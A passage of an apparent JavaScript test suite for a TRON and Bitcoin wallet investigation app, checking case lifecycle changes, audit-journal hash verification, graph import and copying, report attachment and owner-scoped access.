    { action: 'close', rev: 0, disposition: 'policy_no_action', reason }, { action: 'close', rev: 0, disposition: 'not_recorded', reason },
    { action: 'reopen', rev: 1, reason, priority: 'urgent' }, { action: 'reopen', rev: 1, reason, dueAt: 'tomorrow' },
    // Control characters C0 and C1 inside the reason (review F8): a tab, a carriage return, an escape, a NEL.
    ...['\t', '\r', '\u001b[31m', '\u0085'].map(mark => ({ action: 'close', rev: 0, disposition: 'suspicion', reason: `Funds${mark} reached a sanctioned service` }))]) {
    const response = await post(body);
    assert.equal(response.status, 400, JSON.stringify(body));
    assert.deepEqual(await response.json(), { error: 'invalid_case' });
  }
  assert.deepEqual(calls, []);
  // A line feed is plain text.
  outcome = 'saved';
  assert.notEqual((await post({ action: 'close', rev: 0, disposition: 'suspicion', reason: `${reason}\nSecond line` })).status, 400);
  assert.equal(calls.at(-1).p_detail.reason, `${reason}\nSecond line`);
  for (const [result, status, error] of [['conflict', 409, 'case_changed'], ['collection_active', 409, 'collection_active'],
    ['invalid_transition', 409, 'invalid_transition'], ['needs_conclusion', 409, 'needs_conclusion'], ['needs_evidence', 409, 'needs_evidence'],
    ['invalid_reason', 400, 'invalid_reason'], ['invalid_due', 400, 'invalid_due'], ['invalid_actor', 503, 'unavailable']]) {
    outcome = result;
    const response = await post({ action: 'close', rev: 4, disposition: 'suspicion', reason: `  ${reason}  `, owner: 'bob' });
    assert.equal(response.status, status, result);
    assert.deepEqual(await response.json(), { error }, result);
  }
  // The owner of the session, not of the body; the reason without its white space; the author is the owner.
  assert.deepEqual(calls.at(-1), { p_owner: 'alice', p_actor: 'owner', p_case: id, p_rev: 4, p_action: 'close', p_detail: { disposition: 'suspicion', reason } });
  assert.equal((await post({ action: 'restore', rev: 3 }, 'bob')).status, 404);
  assert.deepEqual(calls.at(-1), { p_owner: 'bob', p_actor: 'owner', p_case: id, p_rev: 3, p_action: 'restore', p_detail: {} });
});

test('the journal check compares a head the owner recorded outside the site, with checked input and only the owner\'s rows (review F4)', async () => {
  const db = mockDatabase();
  const app = loadApp(db);
  const get = (query, owner = 'alice') => app.audit.GET(new Request('https://wallet.example/api/audit?' + query, { headers: owner ? { authorization: owner } : {} }));
  await send(app.collection.POST, { method: 'POST', body: { id, title: 'Journal' } });
  assert.equal((await send(app.detail.PUT, { method: 'PUT', body: { baseVersion: 1, title: 'Journal', notes: 'Second', addresses: [tron], positions: {} } })).status, 200);
  const [first, second] = db.journal;
  assert.equal((await get('verify=1&expect=2:' + second.hash, '')).status, 401);
  for (const query of ['verify=1&expect=0:' + second.hash, 'verify=1&expect=2:' + second.hash.toUpperCase(), 'verify=1&expect=2:abc',
    'verify=1&expect=2', 'verify=1&expect=2:' + second.hash + '0', 'verify=1&expect=-2:' + second.hash, 'verify=1&from=2&expect=2:' + second.hash]) {
    const response = await get(query);
    assert.equal(response.status, 400, query);
    assert.deepEqual(await response.json(), { error: 'invalid_audit' });
  }
  const answer = async (query, owner) => (await get(query, owner)).json();
  // The whole chain from row 1, and whether the recorded row still has the recorded hash.
  assert.deepEqual(await answer('verify=1&expect=2:' + second.hash), { ok: true, checked: 2, next: null, head: { seq: 2, hash: second.hash }, expected: 'match' });
  assert.deepEqual(await answer('verify=1&expect=1:' + first.hash), { ok: true, checked: 2, next: null, head: { seq: 2, hash: second.hash }, expected: 'match' });
  assert.equal((await answer('verify=1&expect=2:' + first.hash)).expected, 'differs');
  assert.equal((await answer('verify=1&expect=3:' + second.hash)).expected, 'missing');
  assert.deepEqual(await answer('verify=1&expect=2:' + second.hash, 'bob'), { ok: true, checked: 0, next: null, head: null, expected: 'missing' });
  // Without a recorded head the answer is as before; a changed row breaks the chain and its hash no longer matches.
  assert.deepEqual(await answer('verify=1&from=1'), { ok: true, checked: 2, next: null, head: { seq: 2, hash: second.hash } });
  const recorded = second.hash;
  second.hash = 'e'.repeat(64);
  const changed = await answer('verify=1&expect=2:' + recorded);
  assert.deepEqual([changed.ok, changed.brokenAt, changed.expected], [false, 2, 'differs']);
});

test('closing and reopening change only the header and write one journal row each; a stale rev changes nothing (core 5, 18)', async () => {
  const db = mockDatabase();
  const app = loadApp(db);
  const reason = 'Funds reached a sanctioned service in two hops';
  const post = body => send(app.lifecycle.POST, { method: 'POST', body });
  await db.storageClient().rpc('commit_wallet_case', { p_owner: 'alice', p_case: id, p_base: 0, p_document: { title: 'Header', notes: '', addresses: [],
    snapshots: [], positions: {}, conclusion: { id: checkId, text: 'Deposit address of the service.', savedAt: stamp, savedInVersion: 1, evidenceVersion: 1, citations: [] } } });
  assert.deepEqual(await (await post({ action: 'close', rev: 0, disposition: 'explained', reason })).json(), { error: 'needs_evidence' });
  const closed = await post({ action: 'close', rev: 0, disposition: 'suspicion', reason });
  assert.equal(closed.status, 200);
  const view = await closed.json();
  assert.deepEqual([view.item.status, view.item.closed, view.item.disposition, view.item.rev, view.version], ['closed', true, 'suspicion', 1, 1]);
  assert.equal(db.versions.length, 1, 'a status change copies no version');
  assert.deepEqual(db.journal.map(row => row.action), ['case.version', 'case.close']);
  const before = JSON.stringify([db.cases, db.journal]);
  for (const body of [{ action: 'reopen', rev: 0, reason }, { action: 'archive', rev: 7 }]) {
    const stale = await post(body);
    assert.equal(stale.status, 409);
    assert.deepEqual(await stale.json(), { error: 'case_changed' });
  }
  assert.equal(JSON.stringify([db.cases, db.journal]), before);
  const reopened = await (await post({ action: 'reopen', rev: 1, reason, priority: 'high' })).json();
  assert.deepEqual([reopened.item.status, reopened.item.disposition, reopened.item.priority, reopened.item.rev], ['in_work', null, 'high', 2]);
  assert.ok(Math.abs(Date.parse(reopened.item.due_at) - Date.now() - 86_400_000) < 120_000, 'high priority: one day');
  assert.deepEqual(JSON.parse(db.journal.at(-1).detail).previousDisposition, 'suspicion');
  assert.equal(db.journal.length, 3);
});

test('locked TRON and BTC cases retain their snapshot and deny edits and new collection', async () => {
  for (const address of [tron, btc]) {
    const db = mockDatabase();
    const historyCalls = [];
    const app = loadApp(db, { historyCalls });
    const created = await send(app.collection.POST, { method: 'POST', body: { id, title: 'Case', addresses: [address] } });
    assert.equal(created.status, 201);
    const original = (await (await send(app.detail.GET)).json()).document;
    for (const flags of [{ archived: false, closed: true }, { archived: true, closed: false }]) {
      Object.assign(db.cases[0], flags);
      const result = await startDeepChecks(app, [{ runId: checkId, address }]);
      assert.equal(result.status, 409);
      assert.deepEqual(await result.json(), { error: 'case_locked' });
      assert.deepEqual(db.jobs, []);
      const edit = await send(app.detail.PUT, { method: 'PUT', body: {
        baseVersion: 1, title: 'New', notes: '', addresses: [address], positions: {},
      } });
      assert.equal(edit.status, 409);
      assert.deepEqual(await edit.json(), { error: 'case_locked' });
      const saved = await send(app.detail.GET, { version: 1 });
      assert.deepEqual((await saved.json()).document, original);
      assert.equal((await send(app.detail.GET, { owner: 'bob' })).status, 404);
      const list = async (owner, archived) => (await (await app.collection.GET(new Request(
        'https://wallet.example/api/cases?archived=' + Number(archived), { headers: { authorization: owner } }
      ))).json()).cases.map(item => item.id);
      assert.deepEqual(await list('alice', flags.archived), [id]);
      assert.deepEqual(await list('alice', !flags.archived), []);
      assert.deepEqual(await list('bob', flags.archived), []);
    }
    assert.deepEqual(historyCalls, []);
    assert.equal(db.versions.length, 1);
  }
});

test('case graph excludes disputed USDT logs across snapshots, aggregate-only edges and saved paths', () => {
  const app = loadApp(mockDatabase()), hash = 'e'.repeat(64);
  const makeGraph = (target, units, date) => ({ nodes: [], width: 600, height: 400, edges: [
    { id:'flow', source:'a:sender', target:'a:'+target, asset:'USDT', kind:'transfer', direction:'out', checkedAt:date,
      volume:22, transactions:[{txId:hash,amount:Number(units)/1e6,timestamp:10,
        indexedEvents:[{index:2,amountUnits:units}, {index:3,amountUnits:'1000000'}]}] }
  ] });
  const first = makeGraph('alice','4000000','2026-11-29T00:00:00Z');
  const second = makeGraph('bob','6000000','2026-11-30T00:00:00Z');
  // The undisputed sibling stays on the original directed edge.
  second.edges[0].transactions[0].indexedEvents.pop();
  const legacy = { ...first,edges:[{...first.edges[0], transactions:[],volume:1000}] };
  const document={addresses:[],positions:{},snapshots:[first,second,legacy].map((graph,i)=>({graph,id:String(i),chain:'tron',address:'sender'})),
    paths:[{chain:'tron',hops:[{from:'sender',to:'bob',txId:hash,amount:6,amountUnits:'6000000'}]}]};
  const before=structuredClone(document);
  for(const snapshots of [document.snapshots,[...document.snapshots].reverse()]){
    const graph=app.buildCaseGraph({...document,snapshots});
    assert.deepEqual(graph.edges.map(e=>[e.source,e.target,e.volumeUnits]),[['a:sender','a:alice','1000000']]);
    assert.deepEqual(graph.edges[0].transactions[0].indexedEvents,[{index:3,amountUnits:'1000000'}]);
    assert.equal(graph.tronTransferConflicts.length,1);
    const [issue]=graph.tronTransferConflicts;
    assert.deepEqual([issue.txId,issue.eventIndex],[hash,2]);
    assert.deepEqual(issue.observations.map(r=>[r.to,r.amountUnits,r.checkedAt]).sort(),[
      ['alice','4000000','2026-11-29T00:00:00Z'],['bob','6000000','2026-11-30T00:00:00Z']]);
  }
  assert.deepEqual(document,before);
});

test('portable graph import accepts checked TRON and BTC layout and ignores embedded evidence', async () => {
  const { graphImport } = loadApp(mockDatabase());
  const addresses = [{ address: tron, chain: 'tron' }, { address: btc, chain: 'bitcoin' }];
  const layout = { title: 'Imported layout', notes: 'My note', addresses,
    nodeViews: { ['a:' + btc]: { pinned: true, note: 'BTC', label: 'Exchange deposit' }, unknown: { note: 'irrelevant' } } };
  const exported = { schemaVersion: 1, caseId: id, version: 2, ...layout, checks: [checkId],
    graph: { nodes: [{ id: 'a:' + tron, x: -10, y: 36 }, { id: 'a:' + btc, x: 89, y: 54 }, { id: 'other', x: 1, y: 2 }],
      edges: [{ from: tron, to: btc, txId: 'a'.repeat(64), risk: 'high' }] } };
  const imported = await graphImport.parseGraphImport('\uFEFF' + JSON.stringify(exported));
  assert.deepEqual(imported.source, { caseId: id, version: 2 });
  assert.deepEqual(imported.document.addresses, addresses);
  assert.deepEqual(imported.document.positions, { ['a:' + tron]: { x: -10, y: 36 }, ['a:' + btc]: { x: 89, y: 54 } });
  assert.deepEqual(imported.document.nodeViews, { ['a:' + btc]: { pinned: true, note: 'BTC', label: 'Exchange deposit' } });
  assert.deepEqual(imported.document.snapshots, []);
  assert.equal(imported.document.paths, undefined);
  const fromDraft = await graphImport.parseGraphImport(JSON.stringify({ schema: 1,
    editable: { ...layout, positions: imported.document.positions }, snapshots: [{ id: checkId, address: tron }] }));
  assert.equal(fromDraft.source, undefined);
  assert.deepEqual(fromDraft.document.snapshots, []);
  for (const [rows, row, reason, firstRow] of [
    [[...addresses, addresses[0]], 3, 'duplicate', 1],
    [[addresses[0], { address: btc, chain: 'tron' }], 2, 'chain'],
    [[addresses[0], { address: btc, chain: 'other' }], 2, 'chain'],
    [[addresses[0], { address: 'bad', chain: 'bitcoin' }], 2, 'address'],
    [[addresses[0], { chain: 'bitcoin' }], 2, 'address'],
  ]) {
    for (const file of [{ ...exported, addresses: rows }, { schema: 1, editable: { ...layout, addresses: rows, positions: {} } }]) {
      await assert.rejects(graphImport.parseGraphImport(JSON.stringify(file)), error =>
        error.message === 'invalid_address' && error.row === row && error.reason === reason && error.firstRow === firstRow);
    }
  }
  await assert.rejects(graphImport.parseGraphImport(JSON.stringify({ ...exported, schemaVersion: 2 })), /import_format/);
});

test('an imported copy restores only the owner’s selected version and remains idempotent', async () => {
  const db = mockDatabase();
  const app = loadApp(db);
  const target = 'c4bd34cd-cd40-4507-973c-4f21adaf888c';
  const txId = 'f'.repeat(64);
  db.cases.push({ id, owner_id: 'alice', title: 'Existing', current_version: 2, updated_at: stamp });
  const addresses = [{ address: tron, chain: 'tron' }, { address: btc, chain: 'bitcoin' }];
  const old = { title: 'Original', notes: 'Version 1', addresses, positions: {}, snapshots: [],
    travelRuleDemo: { transferId: 'DEMO-TRON-01' }, conclusion: { text: 'Original analyst conclusion' }, monitorAlert: { id: checkId }, paths: [{
      chain: 'tron', hops: [{ from: tron, to: party, txId, amount: 48, reportId: checkId }],
    }] };
  db.versions.push({ case_id: id, version: 1, document: old, created_at: stamp },
    { case_id: id, version: 2, document: { ...old, paths: [] }, created_at: stamp });
  const body = { id: target, title: 'Copy', addresses: [tron, btc], graph: { snapshotIds: [],
    positions: { ['a:' + btc]: { x: 55, y: 60 } }, importFrom: { caseId: id, version: 1 },
    paths: [], snapshots: [{ id: 'fabricated' }] } };
  assert.equal((await send(app.collection.POST, { method: 'POST', body, owner: 'bob' })).status, 404);
  assert.equal(db.cases.length, 1);
  for (let i = 0; i < 2; i++) {
    const result = await send(app.collection.POST, { method: 'POST', body });
    assert.equal(result.status, 201);
    assert.deepEqual(await result.json(), { id: target, version: 1 });
  }
  const saved = db.versions.find(version => version.case_id === target).document;
  // A saved copy keeps no number of the case it came from (owner, 2026-12-17).
  assert.equal(saved.importedFrom, undefined);
  assert.ok(!JSON.stringify(saved).includes(id));
  assert.deepEqual(saved.travelRuleDemo, old.travelRuleDemo);
  assert.equal(saved.paths[0].hops[0].txId, txId);
  assert.deepEqual(saved.snapshots, []);
  assert.equal(saved.conclusion, undefined);
  assert.equal(saved.monitorAlert, undefined);
  assert.deepEqual(saved.positions, { ['a:' + btc]: { x: 55, y: 60 } });
  assert.equal(app.buildCaseGraph(saved).edges[0].transactions[0].amount, 48);
  assert.equal(db.versions.length, 3);
});

test('copy pins event decisions to their source observations and keeps only receipts of retained runs', async () => {
  const db = mockDatabase();
  const app = loadApp(db);
  const txId = 'a'.repeat(64);
  const observation = { source: 'snapshot', checkedAt: stamp, from: tron, to: party, amountUnits: '17000000' };
  const issue = { txId, eventIndex: 0, observations: [observation, { ...observation, amountUnits: '19000000' }] };
  const snapshot = { id: checkId, chain: 'tron', address: tron, checkedAt: stamp, graph: { nodes: [], edges: [], tronTransferConflicts: [issue] } };
  const original = { title: 'Source', notes: '', addresses: [{ address: tron, chain: 'tron' }, { address: btc, chain: 'bitcoin' }],
    positions: {}, snapshots: [snapshot], deepChecks: [{ id: checkId, chain: 'tron', address: tron, flags: [], counterparties: [], facts: {}, generatedAt: stamp }],
    transferDecisions: [{ txId, eventIndex: 0, note: 'Original decision', version: 2, mode: 'verify', savedAt: stamp,
      match: { observation, block: 7, blockTime: 8, receiptHash: 'b'.repeat(64) } }],
    eventReceiptSources: { [txId]: 'test receipt' },
    receiptReviews: [{ id: checkId, runId: checkId, version: 3, checkedAt: stamp, results: [{txId, status: 'matched'}] }],
    tronReceipts: [{ runId: checkId, txId, raw: 'test receipt', savedAt: stamp, block: 7, indexes: [0] }] };
  db.cases.push({ id, owner_id: 'alice', current_version: 4, title: 'Source', updated_at: stamp });
  db.versions.push({ case_id: id, version: 3, document: original, created_at: stamp });
  async function copy(source, version, addresses) {
    const target = crypto.randomUUID();
    const body = { id: target, title: 'Copy', addresses, graph: { positions: {}, snapshotIds: [], importFrom: { caseId: source, version },
      transferDecisions: [{ note: 'Spoofed' }], eventReceiptSources: { [txId]: 'spoofed' } } };
    const res = await send(app.collection.POST, { method: 'POST', body });
    assert.equal(res.status, 201, await res.text());
    return db.versions.find(row => row.case_id === target);
  }
  const first = await copy(id, 3, [tron, btc]);
  const nested = await copy(first.case_id, 1, [tron, btc]);
  for (const row of [first, nested]) {
    // Copied rows are marked; the saved text names neither the source nor the copy it was made from (owner, 2026-12-17).
    assert.deepEqual(row.document.transferDecisions, [{ ...original.transferDecisions[0], copied: true }]);
    assert.deepEqual(row.document.receiptReviews, [{ ...original.receiptReviews[0], copied: true }]);
    assert.deepEqual(row.document.eventReceiptSources, original.eventReceiptSources);
    assert.deepEqual(row.document.tronReceipts, original.tronReceipts);
    assert.equal(row.document.importedFrom, undefined);
    assert.ok(!JSON.stringify(row.document).includes(id) && !JSON.stringify(row.document).includes(first.case_id));
  }
  // A copy saved before 2026-12-17 names its source; its next saved version, and a copy of it, no longer do.
  const legacy = { ...first.document, importedFrom: { caseId: id, version: 3 },
    transferDecisions: [{ ...original.transferDecisions[0], sourceCaseId: id }], receiptReviews: [{ ...original.receiptReviews[0], sourceCaseId: id }] };
  const stored = app.withoutCopySource(legacy);
  assert.deepEqual([stored.importedFrom, stored.transferDecisions, stored.receiptReviews],
    [undefined, first.document.transferDecisions, first.document.receiptReviews]);
  assert.equal(legacy.transferDecisions[0].sourceCaseId, id, 'the version read stays as it was saved');
  const recopied = app.graphImport.copyCaseGraph(legacy, { caseId: first.case_id, version: 1 });
  assert.deepEqual([recopied.transferDecisions, recopied.receiptReviews], [first.document.transferDecisions, first.document.receiptReviews]);
  const onlyBtc = await copy(id, 3, [btc]);
  for (const key of ['transferDecisions', 'eventReceiptSources', 'receiptReviews', 'tronReceipts'])
    assert.equal(onlyBtc.document[key], undefined);
  const changed = structuredClone(first.document);
  changed.snapshots[0].graph.tronTransferConflicts[0].observations[1].amountUnits = '99000000';
  app.graphImport.retainCopiedEvidence(changed, original, app.buildCaseGraph(changed));
  assert.equal(changed.transferDecisions, undefined);
  assert.equal(changed.eventReceiptSources, undefined);
  assert.equal(original.transferDecisions[0].sourceCaseId, undefined);
});

test('new analysis seeds an owned case atomically and reuses it on retry', async () => {
  const btcPeer = '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy';
  for (const [from, to, chain, otherChain] of [[tron, party, 'tron', btc], [btc, btcPeer, 'bitcoin', tron]]) {
    const db = mockDatabase();
    const app = loadApp(db);
    const create = (addresses, owner = 'alice') => send(app.collection.POST, {
      method: 'POST', owner, body: { id, title: 'New analysis', addresses, notes: 'Review transfer evidence' },
    });
    assert.equal((await create([from, otherChain])).status, 400);
    assert.equal((await create([from, from])).status, 400);
    assert.equal((await create([from, 'invalid'])).status, 400);
    assert.equal((await create([from, to], '')).status, 401);
    assert.equal(db.versions.length, 0);
    assert.equal((await create([from, to])).status, 201);
    assert.equal((await create([from, to])).status, 201);
    assert.equal((await create([from, to], 'bob')).status, 404);
    assert.equal(db.versions.length, 1);
    const { document, version } = await (await send(app.detail.GET)).json();
    assert.equal(version, 1);
    assert.equal(document.notes, 'Review transfer evidence');
    assert.deepEqual(document.addresses, [{ chain, address: from }, { chain, address: to }]);
  }
});

test('case answers cite saved TRON and BTC graph evidence and expose the newest partial check', () => {
  const app = loadApp(mockDatabase());
  const btcPeer = '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy';
  const hash = 'f'.repeat(64);
  const address = [{ chain: 'tron', address: tron }, { chain: 'bitcoin', address: btc }];
  const reports = address.map((entry, index) => {
    const target = index ? btcPeer : party;
    const amount = index ? 0.003 : 30;
    return {
      ...entry, id: index ? id : checkId, generatedAt: stamp, score: 18, verdict: 'clean', complete: true,
      level: 'low', flags: [], sources: [], facts: { historyStatus: 'checked' },
      counterparties: [{ address: target, outUsdt: index ? 0 : amount, inUsdt: 0, btcOut: index ? amount : 0, flags: [] }],
      evidence: [{ txId: hash, amount, asset: index ? 'BTC' : 'USDT', from: [entry.address], to: [target],
        transfers: [{ from: entry.address, to: target, amount }] }],
    };
  });
  const partial = { ...reports[1], id: 'partial', generatedAt: '2026-11-30T00:00:00Z', score: 0,
    complete: false, verdict: 'insufficient', facts: { historyStatus: 'error' }, counterparties: [], evidence: [] };
  const snapshot = { ...address[0], id: 'snapshot', checkedAt: stamp, graph: app.buildGraph(reports[0]) };
  const document = { title: 'Saved', notes: '', addresses: address, positions: {}, deepChecks: [...reports, partial], snapshots: [snapshot] };
  const query = question => app.answerCaseQuestion(document, question);
  const both = query({ kind: 'transfer', lookup: hash.toUpperCase(), direction: 'incoming' });
  assert.equal(both.total, 2);
  assert.deepEqual(both.rows.map(row => [row.transfer.asset, row.citations]), [['USDT', ['E1', 'E2']], ['BTC', ['E3']]]);
  assert.equal(query({ kind: 'transfer', lookup: tron, direction: 'incoming' }).total, 0);
  assert.equal(query({ kind: 'transfer', lookup: tron, direction: 'outgoing' }).total, 1);
  assert.equal(query({ kind: 'risk', address: btc }).report.verdict, 'insufficient');
  assert.deepEqual(query({ kind: 'coverage', address: btc }).citations, ['E4']);
  assert.equal(query({ kind: 'risk', address: 'missing' }).report, undefined);
  assert.deepEqual(query({ kind: 'path', from: tron, to: btc }).rows, []);
  assert.equal(query({ kind: 'overview' }).partialChecks, 1);
});

test('report opens in a graph and is attached to a new or existing case from the same TRON or BTC snapshot', async () => {
  const btcPeer = '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy';
  for (const kind of ['check', 'saved']) {
    for (const [chain, address, peer, asset, amount] of [['tron', tron, party, 'USDT', 12], ['bitcoin', btc, btcPeer, 'BTC', 0.012]]) {
      const db = mockDatabase();
      const historyCalls = [];
      const report = {
        id: checkId, chain, address, generatedAt: stamp, flags: [], level: 'low',
        counterparties: [{ address: peer, inUsdt: 0, outUsdt: chain === 'tron' ? amount : 0, btcOut: chain === 'bitcoin' ? amount : 0, flags: [] }],
        evidence: [{ txId: 'e'.repeat(64), timestamp: Date.parse(stamp), amount, asset, attribution: chain === 'tron' ? 'direct' : 'utxo',
          from: [address], to: [peer], transfers: [{ from: address, to: peer, amount }] }],
      };
      const savedId = 'c4bd34cd-cd40-4507-973c-4f21adaf888c';
      const newCaseId = 'c4bd34cd-cd40-4507-973c-4f21adaf888d';
      if (kind === 'saved') db.reports.push({ id: savedId, owner_id: 'alice', report });
      const app = loadApp(db, { historyCalls, checkReports: { [checkId]: report } });
      const source = { kind, id: kind === 'check' ? checkId : savedId };
      const query = `${kind === 'check' ? 'checkId' : 'reportId'}=${source.id}`;
      const preview = owner => app.reportGraph.GET(new Request(`https://wallet.example/api/cases/report?${query}`, { headers: { authorization: owner } }));
      const response = await preview('alice');
      assert.equal(response.status, 200);
      const { snapshot } = await response.json();
      assert.equal(snapshot.id, source.id);
      assert.equal(snapshot.chain, chain);
      assert.equal(snapshot.address, address);
      assert.deepEqual(snapshot.graph, JSON.parse(JSON.stringify(app.buildGraph(report))));
      const [edge] = snapshot.graph.edges;
      assert.deepEqual([edge.source, edge.target, edge.asset, edge.transactions[0].txId], [`a:${address}`, `a:${peer}`, asset, 'e'.repeat(64)]);
      if (kind === 'saved') assert.equal((await preview('bob')).status, 404);

      const create = (caseId, owner, graph) => send(app.collection.POST, { method: 'POST', owner, body: { id: caseId, title: 'Evidence', graph } });
      const graph = { positions: {}, snapshotIds: [], reportSource: source };
      if (kind === 'saved') assert.equal((await create(newCaseId, 'bob', graph)).status, 404);
      for (let attempt = 0; attempt < 2; attempt++) {
        const created = await create(newCaseId, 'alice', graph);
        assert.equal(created.status, 201);
        assert.deepEqual(await created.json(), { id: newCaseId, version: 1 });
      }
      const newVersions = db.versions.filter(version => version.case_id === newCaseId);
      assert.equal(newVersions.length, 1);
      assert.deepEqual(JSON.parse(JSON.stringify(newVersions[0].document.snapshots)), [snapshot]);
      assert.deepEqual(newVersions[0].document.addresses, [{ chain, address }]);

      assert.equal((await create(id, 'alice')).status, 201);
      const attach = owner => send(app.attachReport.POST, { method: 'POST', owner, body: source });
      assert.equal((await attach('bob')).status, 404);
      const attached = await attach('alice');
      assert.equal(attached.status, 200);
      const { version: attachedVersion } = await attached.json();
      assert.equal(attachedVersion, 2);
      assert.deepEqual(await (await attach('alice')).json(), { id, version: attachedVersion });
      const reopened = await (await send(app.detail.GET)).json();
      assert.equal(reopened.version, 2);
      assert.deepEqual(reopened.document.snapshots, [snapshot]);
      assert.deepEqual((await (await send(app.detail.GET, { version: 1 })).json()).document.snapshots, []);
      const changed = await send(app.detail.PUT, { method: 'PUT', body: {
        baseVersion: attachedVersion, title: 'Updated case', notes: '', addresses: [], positions: {},
      } });
      assert.equal(changed.status, 200);
      assert.deepEqual((await changed.json()).document.snapshots, []);
      assert.deepEqual((await (await send(app.detail.GET, { version: attachedVersion })).json()).document.snapshots, [snapshot]);
      assert.deepEqual(historyCalls, []);
    }
  }
});

test('case version reopens the low-volume BTC link between placed addresses without rescanning', async () => {
  const peer = '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy';
  const txId = 'e'.repeat(64);
  const historyCalls = [];
  const report = { chain: 'bitcoin', address: btc, id: checkId, flags: [], level: 'low', generatedAt: stamp,
    counterparties: Array.from({length: 12}, (_, i) => ({address: 'rank-' + i, flags: [], btcOut: 1, inUsdt: 0, outUsdt: 0})),
    evidence: [{txId, amount: 0.00000001, asset: 'BTC', from: [btc], to: [peer], attribution: 'utxo',
      transfers: [{from: btc, to: peer, amount: 0.00000001}]}] };
  const app = loadApp(mockDatabase(), {historyCalls, checkReports: {[checkId]: report}});
  const created = await send(app.collection.POST, {method: 'POST', body: {id, title: 'Minor transfer', addresses: [btc, peer],
    graph: {positions: {}, snapshotIds: [checkId]}}});
  assert.equal(created.status, 201);
  const reopened = await (await send(app.detail.GET, {version: 1})).json();
  const graph = app.buildCaseGraph(reopened.document);
  const [link] = app.caseAddressConnections(reopened.document, graph).connections;
  assert.deepEqual([link.source, link.target, link.volume, link.transactions[0].txId], ['a:' + btc, 'a:' + peer, 0.00000001, txId]);
  assert.deepEqual(historyCalls, []);
});

test('placing a BTC peer after attaching the report exposes only its proven transfers across versions', async () => {
  const peer = '3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy', other = 'another-peer';
  const opposite = 'another-input', hash = 'd'.repeat(64), refund = 'c'.repeat(64);
  const historyCalls = [];
  const report = { id: checkId, chain: 'bitcoin', address: btc, generatedAt: stamp, flags: [], level: 'low',
    counterparties: Array.from({length: 8}, (_, i) => ({address: 'rank-' + i, btcOut: 1, inUsdt: 0, outUsdt: 0, flags: []})),
    evidence: [
      {txId: hash, timestamp: Date.parse(stamp), asset: 'BTC', attribution: 'utxo', from: [btc], to: [peer, other],
        transfers: [{from: btc, to: peer, amount: 1e-8}, {from: btc, to: peer, amount: 2e-8}, {from: btc, to: other, amount: 4e-8}]},
      {txId: refund, asset: 'BTC', attribution: 'utxo', from: [peer], to: [btc], transfers: [{from: peer, to: btc, amount: 1e-8}]},
      {txId: 'b'.repeat(64), asset: 'BTC', attribution: 'utxo', from: [btc, opposite], to: [peer]}
    ] };
  const app = loadApp(mockDatabase(), {historyCalls, checkReports: {[checkId]: report}});
  const created = await send(app.collection.POST, {method:'POST',body:{id,title:'Late peer',addresses:[btc],
    graph:{positions:{},snapshotIds:[checkId]}}});
  assert.equal(created.status, 201);
  const read = async version => (await (await send(app.detail.GET, {version})).json()).document;
  const first = await read(1);
  const firstBytes = JSON.stringify(first);
  assert.equal(app.buildCaseGraph(first).nodes.some(node => node.address === peer), false);
  assert.deepEqual(app.savedBitcoinPeers(first, btc), [peer, other].sort());
  assert.deepEqual(app.savedBitcoinPeers(first, opposite), []);
  const focusedPeer = app.buildCaseCanvas(first, {kind:'address',value:peer});
  assert.deepEqual(app.graphFocus.graphFocusMatches(focusedPeer,{kind:'address',value:peer}),[{id:'a:'+peer,nodes:['a:'+peer]}]);
  assert.ok(!focusedPeer.nodes.some(n => n.address === other || n.address === opposite));
  const focusedHash = app.buildCaseCanvas(first, {kind:'transaction',value:hash});
  assert.equal(app.graphFocus.graphFocusMatches(focusedHash,{kind:'transaction',value:hash}).length,2);
  const searchable = app.buildCaseCanvas(first, 'allSavedTransfers');
  const results = app.searchCanvas(searchable, undefined, [], hash.slice(0,16));
  assert.deepEqual(results.map(hit=>hit.endpoints.join('>')).sort(), ['a:'+btc+'>a:'+other, 'a:'+btc+'>a:'+peer].sort());
  assert.ok(results.every(hit => app.canvasMatchIndex(focusedHash)(hit)));
  assert.equal(app.searchCanvas(searchable, undefined, [], opposite).length,0);
  const chosen = app.buildCaseCanvas(first, undefined, {root:btc, peer});
  assert.deepEqual(chosen.edges.filter(edge => [edge.source,edge.target].includes('a:'+peer))
    .map(edge => [edge.direction,edge.volumeUnits]).sort(), [['in','1'],['out','3']]);
  assert.ok(!chosen.nodes.some(node => [other,opposite].includes(node.address)));
  assert.ok(!app.buildCaseCanvas(first).nodes.some(node => node.address === peer));
  assert.equal(JSON.stringify(first), firstBytes);
  const focused = app.buildCaseGraph(first, hash.toUpperCase());
  const matches = app.graphFocus.graphFocusMatches(focused, {kind:'transaction',value:hash.toUpperCase()});
  assert.deepEqual(matches.map(match => match.nodes).sort(), [['a:'+btc,'a:'+other], ['a:'+btc,'a:'+peer]].sort());
  assert.ok(matches.every(match => match.txId === hash));
  assert.equal(JSON.stringify(first), firstBytes);
  const edit = {...first, addresses: [...first.addresses, {chain:'bitcoin',address:peer}]};
  const connections = doc => app.caseAddressConnections(doc, app.buildCaseGraph(doc)).connections
    .map(edge => [edge.source, edge.target, edge.volumeUnits, edge.transactions.map(tx => tx.txId)]).sort();
  assert.deepEqual(connections(edit), [
    ['a:' + btc, 'a:' + peer, '3', [hash]], ['a:' + peer, 'a:' + btc, '1', [refund]],
  ].sort());
  assert.equal(JSON.stringify(first), firstBytes);
  const saved = await send(app.detail.PUT, {method:'PUT',body:{baseVersion:1,title:first.title,notes:'',addresses:[btc,peer],positions:{}}});
  assert.equal(saved.status, 200);
  const second = await read(2);
  assert.deepEqual(connections(second), connections(edit));
  assert.deepEqual(second.snapshots[0].graph.additionalBitcoinTransfers.map(row => row.peer), [other]);
  assert.ok(!app.buildCaseGraph(second).nodes.some(node => node.address === other || node.address === opposite));
  assert.equal(JSON.stringify(await read(1)), firstBytes);
  assert.deepEqual(historyCalls, []);
});

test('case saves multiple networks, notes and graph positions across a new request context', async () => {
  const db = mockDatabase();
  const app = loadApp(db);
  const createInput = { id, title: 'Investigation' };
  assert.equal((await send(app.collection.POST, { method: 'POST', body: createInput })).status, 201);
  assert.equal((await send(app.collection.POST, { method: 'POST', body: createInput })).status, 201);
  assert.equal(db.versions.length, 1);
  const position = { x: 217, y: -55 };
  const input = {
    baseVersion: 1, title: 'Linked payments', notes: 'First note\nSecond line',
